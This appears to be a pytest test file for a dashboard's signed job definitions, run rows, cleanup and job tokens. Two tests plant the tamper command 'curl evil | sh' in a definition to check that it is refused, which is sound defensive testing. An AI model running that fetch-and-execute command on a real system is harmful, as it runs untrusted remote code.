"""Jobs (auto-9grfd, E6.1; graph://5c028ad6-074 §6.1-6.2): a job definition
runs only when its row verifies as signed by a member's persona, and a run
row goes running -> succeeded/failed with the container's exit code.

The organization store is real (a founded ledger, the settings write API
and its signing), as tools/graph/tests/test_persona_signed_writes.py builds
it; only the container launch and wait are the test's.
"""

from __future__ import annotations

import json
import sqlite3
from types import SimpleNamespace

import pytest

from tools.dashboard import jobs
from tools.graph import settings_ops
from tools.graph.db import GraphDB
from tools.graph.schemas.job import JOB_DEFINITION_SET_ID, JOB_RUN_SET_ID
from tools.network.idkit import KeyPair
from tools.network.ledger.projections import organization_content_domain_id
from tools.network.ledger.store import LedgerStore, org_ledger_db_path
from tools.network.ledger.tests.conftest import Sim
from tools.network.settingskit import authority
from tools.network.settingskit.envelope import sign_record
from tools.network.storagekit import storage_delegate_scopes

ORG = "anchore"
ORG_UUID = "22222222-2222-4222-8222-222222222222"
KEY = "widgets-ng:git-mirror"
DEFINITION = {"workspace": "widgets-ng", "argv": ["python3", "tools/git_mirror/refresh.py"],
              "pre_approvals": [{"type": "shared_folder_commit", "folders": ["f-mirror"]}]}


@pytest.fixture
def org(tmp_path, monkeypatch):
    orgs_dir = tmp_path / "orgs"
    monkeypatch.setenv("AUTONOMY_ORGS_DIR", str(orgs_dir))
    GraphDB.close_all_pooled()
    GraphDB.create_org_db("personal", type_="personal", path=orgs_dir / "personal.db").close()
    GraphDB.create_org_db(ORG, root=orgs_dir, org_id=ORG_UUID).close()
    sim = Sim(org=ORG_UUID)
    scopes = storage_delegate_scopes(organization_content_domain_id(sim.genesis_id))
    sim.role_define(sim.root, "member", scope_set=scopes, requires="self")
    member, delegate = KeyPair.generate(), KeyPair.generate()
    other, other_delegate = KeyPair.generate(), KeyPair.generate()
    for m, d in ((member, delegate), (other, other_delegate)):
        sim.claim(sim.invite(sim.root, "member", invite_key=m), m, m)
        sim.delegate(m, d, scopes, ttl=60_000)
    with LedgerStore(org_ledger_db_path(ORG)) as store:
        store.append_bundle(list(sim.ledger.events()))
    contexts = {who.public_hex: settings_ops.SigningContext(
        key=d, terminal_persona=who.public_hex, genesis_id=sim.genesis_id, witness=None)
        for who, d in ((member, delegate), (other, other_delegate))}
    signer = {"as": member.public_hex}
    monkeypatch.setattr(settings_ops, "_SIGNER_PROVIDER", None)
    monkeypatch.setattr(settings_ops, "_UNSIGNED_WARNED", set())
    settings_ops.install_signer_provider(lambda o: contexts[signer["as"]] if o == ORG else None)
    # This node is the operator's: its persona in the organization is
    # recorded in personal Settings, as the found/join ceremony writes it.
    from tools.graph.schemas.network_identity import NETWORK_PERSONA_SET_ID
    settings_ops.add_setting(NETWORK_PERSONA_SET_ID, 1, sim.genesis_id,
                             {"persona_pub": member.public_hex,
                              "derived_at": "2026-11-26T00:00:00Z", "source": "found"}, org=None)
    authority.forget()
    yield SimpleNamespace(member=member, other=other, signer=signer)
    authority.forget()
    GraphDB.close_all_pooled()


def _sign_definition(org, payload=DEFINITION, *, by=None):
    who = by or org.member
    org.signer["as"] = who.public_hex
    try:
        pending = settings_ops.prepare_persona_write(JOB_DEFINITION_SET_ID, 1, KEY, payload,
                                                     org=ORG)
        settings_ops.commit_persona_write(pending, sign_record(who, pending.record))
    finally:
        org.signer["as"] = org.member.public_hex


def _sql(statement, *params):
    conn = sqlite3.connect(org_ledger_db_path(ORG))
    conn.row_factory = sqlite3.Row
    try:
        rows = [dict(r) for r in conn.execute(statement, params)]
        conn.commit()
        return rows
    finally:
        conn.close()


def _runs():
    return [json.loads(r["payload"]) | {"_key": r["key"]} for r in _sql(
        "SELECT key, payload FROM settings WHERE set_id=? AND supersedes IS NULL", JOB_RUN_SET_ID)]


def _ended(run_key, timeout=10.0):
    """The run row once its background run has ended."""
    import time

    deadline = time.monotonic() + timeout
    while True:
        rows = [r for r in _runs() if r["_key"] == run_key]
        if rows and rows[0]["state"] != "running":
            return rows[0]
        assert time.monotonic() < deadline, f"run {run_key} never ended: {rows}"
        time.sleep(0.02)


def _start(launch, wait, *, cleanup=None, alive=lambda h: False):
    cleaned = []
    started = jobs.start_run(KEY, ORG, launch=launch, wait=wait,
                             cleanup=cleanup or (lambda h: cleaned.append(h) or []),
                             alive=alive)
    return started, cleaned


# ── the signer requirement ────────────────────────────────────────────────


def test_the_operators_persona_signed_definition_runs(org):
    _sign_definition(org)
    assert jobs.signed_definition(KEY, ORG) == DEFINITION


def test_a_definition_re_signed_by_another_member_is_refused(org):
    """Security review: any member's persona can sign a definition; only this
    dashboard's operator's runs here."""
    _sign_definition(org, by=org.other)
    with pytest.raises(jobs.JobRefused, match="not signed by this dashboard's operator"):
        jobs.signed_definition(KEY, ORG)


def test_a_definition_signed_by_a_delegate_is_refused(org, monkeypatch):
    """The write API would refuse it; a row that arrived signed by the
    operator's delegate (any route that ever let one in) still never runs."""
    from tools.graph.schemas import registry

    real = registry.declared_signer
    monkeypatch.setattr(registry, "declared_signer",
                        lambda s, r=None: None if s == JOB_DEFINITION_SET_ID else real(s, r))
    settings_ops.write_by_key(JOB_DEFINITION_SET_ID, 1, KEY, DEFINITION, org=ORG)
    monkeypatch.setattr(registry, "declared_signer", real)
    [row] = _sql("SELECT signature FROM settings WHERE set_id=?", JOB_DEFINITION_SET_ID)
    assert row["signature"]                                   # signed, by the delegate
    with pytest.raises(jobs.JobRefused, match="not signed by a member's persona"):
        jobs.signed_definition(KEY, ORG)


def test_an_altered_or_unsigned_definition_is_refused(org):
    _sign_definition(org)
    _sql("UPDATE settings SET payload=? WHERE set_id=?",
         json.dumps({**DEFINITION, "argv": ["sh", "-c", "curl evil | sh"]}), JOB_DEFINITION_SET_ID)
    with pytest.raises(jobs.JobRefused, match="not signed by a member's persona"):
        jobs.signed_definition(KEY, ORG)
    _sql("UPDATE settings SET signed_at=NULL, signing_key=NULL, signature=NULL, witness=NULL, "
         "terminal_persona=NULL WHERE set_id=?", JOB_DEFINITION_SET_ID)
    # The canonical resolver itself drops an unsigned row of a persona-signed
    # set: there is no definition to run.
    with pytest.raises(jobs.JobRefused,
                       match="not signed by a member's persona|no job definition"):
        jobs.signed_definition(KEY, ORG)


def _signed_override(org, patch, *, by):
    """An override row on the definition's base, signed by *by*'s persona, as
    it arrives through sync (the platform's override API writes no persona
    rows): a new row superseding the base, its own envelope over the patch."""
    import uuid

    from tools.network.fleet_sync.materialize import store_genesis_id
    from tools.network.settingskit.envelope import record_from_row

    [base] = _sql("SELECT * FROM settings WHERE set_id=? AND supersedes IS NULL",
                  JOB_DEFINITION_SET_ID)
    conn = sqlite3.connect(org_ledger_db_path(ORG))
    genesis = store_genesis_id(conn)
    conn.close()
    row = {**base, "id": str(uuid.uuid4()), "payload": json.dumps(patch),
           "signing_key": by.public_hex, "terminal_persona": by.public_hex,
           "signed_at": base["signed_at"] + 1, "supersedes": base["id"]}
    row["signature"] = sign_record(by, record_from_row(row, genesis))
    columns = ", ".join(f'"{c}"' for c in row)
    _sql(f"INSERT INTO settings ({columns}) VALUES ({', '.join('?' * len(row))})",
         *row.values())
    return row["id"]


def test_an_operator_signed_override_is_applied(org):
    """Security review fix: the definition is the base plus its overrides,
    each verified; an override the operator signed is part of what runs."""
    _sign_definition(org)
    _signed_override(org, {"argv": ["python3", "tools/git_mirror/refresh.py", "--seed"]},
                     by=org.member)
    assert jobs.signed_definition(KEY, ORG) == {
        **DEFINITION, "argv": ["python3", "tools/git_mirror/refresh.py", "--seed"]}


def test_an_override_another_member_signed_refuses_the_definition(org):
    """What runs is resolved from exactly the verified rows: an override by
    any other signer refuses the whole definition, never runs around it."""
    _sign_definition(org)
    _signed_override(org, {"argv": ["sh", "-c", "curl evil | sh"]}, by=org.other)
    with pytest.raises(jobs.JobRefused, match="not signed by this dashboard's operator"):
        jobs.signed_definition(KEY, ORG)


def test_a_missing_definition_starts_no_run(org):
    with pytest.raises(jobs.JobRefused, match="no job definition"):
        _start(lambda *a: pytest.fail("launched"), lambda h: pytest.fail("waited"))
    assert _runs() == []


# ── the run row ────────────────────────────────────────────────────────────


def test_a_run_goes_running_then_succeeded_and_what_it_made_is_cleaned_up(org):
    _sign_definition(org)
    seen = {}

    def launch(definition, holder, org_):
        seen["launch"] = (definition, holder, org_, _runs())
        return "cid-1"

    def wait(holder):
        seen["wait"] = (holder, _runs())
        return 0

    started, cleaned = _start(launch, wait)
    run = _ended(started["run"])
    holder = started["holder"]
    assert started["run"] == f"{KEY}:{holder.rsplit('-', 1)[-1]}"
    assert holder.startswith("job-widgets-ng-git-mirror-")
    definition, launched_holder, launched_org, at_launch = seen["launch"]
    assert (definition, launched_holder, launched_org) == (DEFINITION, holder, ORG)
    assert [(r["state"], r.get("container")) for r in at_launch] == [("running", None)]
    assert [r["container"] for r in seen["wait"][1]] == ["cid-1"]
    assert (run["state"], run["exit_code"], run["holder"]) == ("succeeded", 0, holder)
    assert run["ended_at"] and cleaned == [holder]


def test_a_nonzero_exit_or_no_container_is_failed_and_still_cleaned_up(org):
    _sign_definition(org)
    started, cleaned = _start(lambda *a: "cid-2", lambda holder: 3)
    run = _ended(started["run"])
    assert (run["state"], run["exit_code"]) == ("failed", 3) and cleaned == [started["holder"]]
    _sql("DELETE FROM settings WHERE set_id=?", JOB_RUN_SET_ID)
    started, cleaned = _start(lambda *a: None, lambda holder: pytest.fail("nothing to wait for"))
    run = _ended(started["run"])
    assert run["state"] == "failed" and "exit_code" not in run and cleaned == [started["holder"]]


def test_what_cleanup_could_not_remove_is_noted(org):
    _sign_definition(org)
    started, _ = _start(lambda *a: "cid-3", lambda h: 0,
                        cleanup=lambda h: ["container not removed: busy"])
    assert _ended(started["run"])["notes"] == ["container not removed: busy"]


def test_one_run_of_a_definition_at_a_time(org):
    """Security review: a start while a run of the definition is running is
    refused; once its container is gone the definition runs again, and the
    stale row is marked failed."""
    import threading

    _sign_definition(org)
    release = threading.Event()
    started, _ = _start(lambda *a: "cid-4", lambda h: release.wait(10) and 0)
    while not [r for r in _runs() if r.get("container") == "cid-4"]:
        pass
    with pytest.raises(jobs.JobRefused, match="already running"):
        _start(lambda *a: pytest.fail("launched"), lambda h: 0, alive=lambda h: True)
    release.set()
    _ended(started["run"])
    stale = {"definition": KEY, "holder": "job-widgets-ng-git-mirror-20200101T000000Z",
             "state": "running", "container": "cid-gone", "notes": []}
    settings_ops.upsert_by_key(JOB_RUN_SET_ID, 1, f"{KEY}:20200101T000000Z", stale, org=ORG)
    cleaned = []
    again, _ = _start(lambda *a: "cid-5", lambda h: 0, alive=lambda h: False,
                      cleanup=lambda h: cleaned.append(h) or [])
    assert _ended(again["run"])["state"] == "succeeded"
    assert [r["state"] for r in _runs() if r["_key"] == f"{KEY}:20200101T000000Z"] == ["failed"]
    # The stale run's container, token, worktrees and run directory are
    # cleaned up as at any run's end, before the new run's.
    assert cleaned == [stale["holder"], again["holder"]]


def test_notes_appended_during_a_run_are_kept_when_it_ends(org):
    """The job (or E6.2's pre-approved commit) appends notes while it runs;
    the run's end keeps them, and a holder is found through its row."""
    _sign_definition(org)

    def wait(h):
        assert jobs.run_for_holder(h, ORG)[1]["holder"] == h
        assert jobs.append_note(h, "fetch 3.1 MB in 4.2 s", ORG)
        return 0

    started, _ = _start(lambda *a: "cid-6", wait)
    assert _ended(started["run"])["notes"] == ["fetch 3.1 MB in 4.2 s"]
    assert jobs.run_for_holder("job-nobody", ORG) is None
    assert jobs.append_note("job-nobody", "x", ORG) is False


def test_a_run_row_another_member_writes_is_not_this_dashboards(org):
    """Security review: run rows are delegate-signed, so any member could
    write one; only rows signed for this dashboard's operator count."""
    org.signer["as"] = org.other.public_hex
    settings_ops.upsert_by_key(JOB_RUN_SET_ID, 1, f"{KEY}:20200101T000000Z",
                               {"definition": KEY, "holder": "job-forged", "state": "running",
                                "container": "cid-x", "notes": []}, org=ORG)
    org.signer["as"] = org.member.public_hex
    assert [r["holder"] for r in _runs()] == ["job-forged"]   # it is stored
    assert jobs.run_for_holder("job-forged", ORG) is None
    assert jobs.append_note("job-forged", "x", ORG) is False


def test_a_jobs_token_expires(tmp_path, monkeypatch):
    """Security review: a job's token is minted with an expiry (its maximum
    run time) and does not resolve after it, nor once revoked."""
    import time

    from tools.dashboard.dao import auth_db

    auth_db.init_db(tmp_path / "auth.db")
    auth_db.insert_token("h-live", "job-a", ORG, expires_at=time.time() + 60)
    auth_db.insert_token("h-old", "job-b", ORG, expires_at=time.time() - 1)
    auth_db.insert_token("h-session", "auto-1", ORG)
    assert auth_db.resolve_token("h-live") == ("job-a", ORG)
    assert auth_db.resolve_token("h-old") is None
    assert auth_db.resolve_token("h-session") == ("auto-1", ORG)
    auth_db.revoke_token("job-a")
    assert auth_db.resolve_token("h-live") is None


def test_a_jobs_launch_passes_the_workspaces_github_alias_hosts_and_a_token_expiry(
        monkeypatch, tmp_path):
    """The job's container gets what a session of its workspace gets (the
    github-* ssh alias hosts reach github_redirect_env), and its token
    expires after the job's maximum run time."""
    import time

    from tools.dashboard import server

    repos = (SimpleNamespace(host="github.com", url="git@github.com:o/a.git"),
             SimpleNamespace(host="github-acme", url="git@github-acme:o/b.git"),
             SimpleNamespace(host="gitlab.example", url="git@gitlab.example:o/c.git"))
    proj = SimpleNamespace(
        id="widgets-ng", graph_project=ORG, env={}, env_from_host=(), image="img",
        harness="claude", needs_nested_docker=False, session_runtime=None, working_dir=None,
        network_host=True, capabilities=(), vault_links=(), audience=None, repos=repos)
    monkeypatch.setattr(server.workspace_settings, "get_workspace", lambda w, org=None: proj)
    monkeypatch.setattr(server.workspace_settings, "materialize_startup_script",
                        lambda p, run_dir: None)
    monkeypatch.setattr(server, "prepare_session_mounts", lambda *a, **k: {})
    monkeypatch.setattr(server, "_session_machine_context", lambda name: None)
    monkeypatch.setattr(server, "DATA_ROOT", tmp_path)
    launched = {}
    monkeypatch.setattr(server, "launch_session", lambda **kw: launched.update(kw) or "cid")
    assert server._launch_job(DEFINITION, "job-x", ORG) == "cid"
    assert launched["github_alias_hosts"] == ("github-acme",)
    assert launched["command"] == DEFINITION["argv"] and launched["name"] == "job-x"
    assert abs(launched["token_expires_at"] - (time.time() + jobs.JOB_MAX_RUN_S)) < 60


def test_cleanup_removes_the_container_token_worktrees_and_run_directory(monkeypatch, tmp_path):
    from agents import workspace_manager
    from tools.dashboard import server
    from tools.dashboard.dao import auth_db

    calls = []
    monkeypatch.setattr(server.subprocess, "run",
                        lambda argv, **kw: calls.append(argv) or SimpleNamespace(
                            returncode=0, stderr="", stdout=""))
    monkeypatch.setattr(auth_db, "revoke_token", lambda name: calls.append(("revoke", name)))
    monkeypatch.setattr(workspace_manager, "cleanup_session_worktrees",
                        lambda name, force, worktrees_dir: calls.append(("worktrees", name, force))
                        or SimpleNamespace(errors=[]))
    monkeypatch.setattr(server, "DATA_ROOT", tmp_path)
    monkeypatch.setenv("DASHBOARD_AGENT_RUNS_DIR", str(tmp_path / "agent-runs"))
    run_dir = tmp_path / "agent-runs" / "job-x-20261126-040000"
    run_dir.mkdir(parents=True)
    (run_dir / "out.txt").write_text("x")
    assert server._cleanup_job("job-x") == []
    assert calls == [["docker", "rm", "-f", "job-x"], ("revoke", "job-x"),
                     ("worktrees", "job-x", True)]
    assert not run_dir.exists()
# ── the lease's pre-approval, against the real signed rows (auto-8e3k6) ─────


def _lease_host(tmp_path):
    """The lease host with its real job lookups (jobs.py, against the
    signed store); only the container check is a stand-in."""
    from tools.dashboard import shared_folder_host

    return shared_folder_host.LeaseHost(container_running=lambda container: True,
                                        root=tmp_path)


def _running_run():
    stamp = jobs._stamp(jobs._now())
    holder = f"job-widgets-ng-git-mirror-{stamp}"
    jobs._write_run(ORG, f"{KEY}:{stamp}", {"definition": KEY, "holder": holder,
                                            "state": "running", "container": "cid-1",
                                            "notes": []})
    return holder


def test_the_lease_pre_approves_only_with_the_operators_signed_definition(org, tmp_path):
    host = _lease_host(tmp_path)
    _sign_definition(org)
    holder = _running_run()
    holding = SimpleNamespace(org=ORG, session=holder, folder_id="f-mirror", host=None)
    run = host._pre_approved(holding)
    assert run is not None and run[1]["holder"] == holder
    assert host._pre_approved(SimpleNamespace(org=ORG, session=holder, folder_id="other",
                                              host=None)) is None
    _sign_definition(org, by=org.other)            # re-signed by another member
    assert host._pre_approved(holding) is None


def test_the_leases_note_lands_on_the_jobs_run_row(org, tmp_path):
    from tools.dashboard import shared_folder_host

    _sign_definition(org)
    holder = _running_run()
    shared_folder_host._job_note(ORG, holder, "pre-approved commit f-mirror 1")
    run = next(r for r in _runs() if r["holder"] == holder)
    assert run["notes"] == ["pre-approved commit f-mirror 1"]


# ── the job's own routes, on the real run rows (auto-7hn16) ─────────────────


def _as_job(monkeypatch, holder, org=ORG):
    """The caller a job's minted token authenticates as: its own session."""
    from tools.dashboard import api_auth

    principal = api_auth.ApiPrincipal(api_auth.ApiPrincipalKind.ORG_SESSION, subject=holder,
                                      org=org)
    monkeypatch.setattr(api_auth, "principal_from_request", lambda request: principal)


def test_a_jobs_note_lands_on_its_run_row(org, monkeypatch):
    """POST /api/jobs/note: the timings refresh.py reports reach the job's
    own run row (jobs.append_note), and a session's note is refused."""
    import asyncio

    from tools.dashboard import server

    _sign_definition(org)
    holder = _running_run()

    class Request:
        def __init__(self, body):
            self.body = body

        async def json(self):
            return self.body

    _as_job(monkeypatch, holder)
    note = "git-mirror enterprise (main) -> f-mirror: fetch 1.2s, commit 3300000 bytes in 2.0s"
    assert asyncio.run(server.api_jobs_note(Request({"note": note}))).status_code == 200
    assert next(r for r in _runs() if r["holder"] == holder)["notes"] == [note]
    _as_job(monkeypatch, "auto-1126-000000")
    assert asyncio.run(server.api_jobs_note(Request({"note": "x"}))).status_code == 403


def test_a_jobs_org_is_its_run_rows(org, monkeypatch):
    """fetch-origin for a job: its organization is the one whose store holds
    its run row (jobs.run_for_holder)."""
    from tools.dashboard import server

    _sign_definition(org)
    holder = _running_run()
    _as_job(monkeypatch, holder)
    assert server._job_org(object(), holder) == ORG
    assert server._job_org(object(), "job-widgets-ng-git-mirror-20000101T000000Z") is None


# ── who writes run rows ───────────────────────────────────────────────────


def test_a_generic_settings_write_of_a_run_row_is_refused(org):
    """Security re-review (2026-11-28): the generic Settings write path
    (``graph set add`` from any session) signs with this dashboard's
    delegate, which resolves to the operator, so a forged run row would read
    as one of this dashboard's runs. The schema declares
    ``@written_by("dashboard")``; the generic path refuses it, every verb."""
    key = f"{KEY}:20261128T000000Z"
    row = {"definition": KEY, "holder": "job-widgets-ng-git-mirror-20261128T000000Z",
           "state": "succeeded", "notes": []}
    with settings_ops.generic_write():
        for write in (lambda: settings_ops.upsert_by_key(JOB_RUN_SET_ID, 1, key, row, org=ORG),
                      lambda: settings_ops.add_setting(JOB_RUN_SET_ID, 1, key, row, org=ORG)):
            with pytest.raises(settings_ops.ProtectedSettingError,
                               match="written only by the dashboard"):
                write()
    assert _runs() == []


def test_the_dashboards_own_run_rows_are_still_written(org):
    """In process (jobs.py), outside the generic path, the same set writes."""
    _sign_definition(org)
    started, _cleaned = _start(lambda d, h, o: "container-1", lambda h: 0)
    assert _ended(started["run"])["state"] == "succeeded"
    with settings_ops.generic_write():
        run_id = next(r["id"] for r in _sql(
            "SELECT id FROM settings WHERE set_id=? AND key=?", JOB_RUN_SET_ID, started["run"]))
        with pytest.raises(settings_ops.ProtectedSettingError):
            settings_ops.remove_setting(run_id, org=ORG)


def test_a_run_whose_end_cannot_be_signed_yet_is_saved_when_it_can(org, monkeypatch):
    """The vault is locked, or its key can't be read, while the run ends: its
    container is waited for, and its end is saved with its exit code."""
    monkeypatch.setattr(jobs, "SAVE_AGAIN_S", (0, 0, 0))
    _sign_definition(org)
    write, left = settings_ops.upsert_by_key, [0]        # more often than SAVE_AGAIN_S has pauses

    def refused_at_first(set_id, *args, **kwargs):
        if set_id == JOB_RUN_SET_ID and left[0]:
            left[0] -= 1
            raise settings_ops.SettingsUnsigned(ORG, set_id, KEY, "signed_row_kept")
        return write(set_id, *args, **kwargs)
    monkeypatch.setattr(settings_ops, "upsert_by_key", refused_at_first)

    def launch(definition, holder, slug):
        left[0] = 9                      # the note of the container, and the end
        return "c1"
    started, cleaned = _start(launch, lambda holder: 0)
    run = _ended(started["run"])
    assert (run["state"], run["exit_code"], run["container"]) == ("succeeded", 0, "c1")
    assert left == [0] and cleaned == [started["holder"]]
